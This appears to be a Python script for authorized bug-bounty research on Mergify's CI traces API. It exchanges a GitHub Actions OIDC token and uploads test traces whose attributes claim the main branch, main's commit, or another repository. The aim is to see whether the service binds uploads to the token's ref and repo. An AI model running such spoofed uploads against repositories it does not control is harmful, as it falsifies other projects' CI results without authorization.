"""T1/T2: ¿Mergify ata los resultados subidos a /traces al ref y al repo del token OIDC?

Investigación HackerOne (programa Mergify) sobre orgs propias. Corre en un runner de GitHub Actions.
Imprime solo status y respuesta; el token se enmascara.
"""
import gzip
import json
import os
import secrets
import time

import requests
from opentelemetry.exporter.otlp.proto.common.trace_encoder import encode_spans
from opentelemetry.sdk.resources import Resource
from opentelemetry.sdk.trace import TracerProvider
from opentelemetry.sdk.trace.export import SimpleSpanProcessor
from opentelemetry.sdk.trace.export.in_memory_span_exporter import InMemorySpanExporter

API = "https://api.mergify.com/v1"
UA = "h1-research (HackerOne)"
OWNER, REPO = "h1lab-mrg-a", "mq-test-a"


def exchange() -> str:
    r = requests.get(
        os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=https://api.mergify.com",
        headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]},
        timeout=30,
    )
    idt = r.json()["value"]
    print(f"::add-mask::{idt}")
    r = requests.post(f"{API}/ci/oidc/exchange", json={"id_token": idt}, headers={"User-Agent": UA}, timeout=30)
    print("EXCHANGE", r.status_code, r.text[:200] if r.status_code != 200 else "ok")
    tok = r.json()["token"]
    print(f"::add-mask::{tok}")
    return tok


def upload(tok: str, label: str, test_name: str, res_attrs: dict) -> None:
    exporter = InMemorySpanExporter()
    run_id = secrets.token_hex(8)
    attrs = {
        "test.run.id": run_id,
        "cicd.pipeline.name": "h1-traces",
        "cicd.pipeline.task.name": f"h1-{label}",
        "cicd.provider.name": "github_actions",
        "test.framework": "pytest",
        "telemetry.sdk.language": "python",
        **res_attrs,
    }
    provider = TracerProvider(resource=Resource(attrs))
    provider.add_span_processor(SimpleSpanProcessor(exporter))
    tracer = provider.get_tracer("pytest-mergify")
    with tracer.start_as_current_span("pytest session", attributes={"test.scope": "session"}):
        with tracer.start_as_current_span(
            test_name,
            attributes={
                "test.scope": "case",
                "test.case.name": f"tests/test_h1.py::{test_name}",
                "code.filepath": "tests/test_h1.py",
                "code.function": test_name,
                "test.case.result.status": "failed",
                "exception.type": "AssertionError",
                "exception.message": f"h1 research marker {label}",
            },
        ):
            time.sleep(0.05)
    provider.shutdown()
    body = encode_spans(exporter.get_finished_spans()).SerializeToString()
    r = requests.post(
        f"{API}/ci/{OWNER}/repositories/{REPO}/traces",
        data=gzip.compress(body),
        headers={
            "Authorization": f"Bearer {tok}",
            "Content-Type": "application/x-protobuf",
            "Content-Encoding": "gzip",
            "User-Agent": UA,
        },
        timeout=30,
    )
    shown = {k: v for k, v in res_attrs.items()}
    print(f"UPLOAD [{label}] run={run_id} test={test_name} attrs={json.dumps(shown)} -> {r.status_code} {r.text[:300]}")
    time.sleep(1)


def main() -> None:
    tok = exchange()
    branch = os.environ["GITHUB_REF_NAME"]
    sha = os.environ["GITHUB_SHA"]
    main_sha = os.environ["MAIN_SHA"]
    print(f"INFO branch={branch} sha={sha} main_sha={main_sha}")
    if branch == "main":
        # Control positivo de T1: upload honesto desde un job que corre en main.
        upload(tok, "M0-main-honest", "h1_t1_main_honest", {"vcs.ref.head.name": "main", "vcs.ref.head.revision": sha})
        print("FIN")
        return
    upload(tok, "U0-control", "h1_t1_control_honest", {"vcs.ref.head.name": branch, "vcs.ref.head.revision": sha})
    upload(tok, "U1-spoof-main", "h1_t1_spoof_main", {"vcs.ref.head.name": "main", "vcs.ref.head.revision": main_sha})
    upload(tok, "U2-spoof-name", "h1_t1_spoof_name_only", {"vcs.ref.head.name": "main", "vcs.ref.head.revision": sha})
    upload(
        tok,
        "U3-cross-repo",
        "h1_t2_cross_repo",
        {
            "vcs.ref.head.name": branch,
            "vcs.ref.head.revision": sha,
            "vcs.repository.name": "h1lab-mrg-b/mq-test-b",
            "vcs.repository.id": 1483734217,
            "vcs.repository.url.full": "https://github.com/h1lab-mrg-b/mq-test-b",
        },
    )
    print("FIN")


if __name__ == "__main__":
    main()
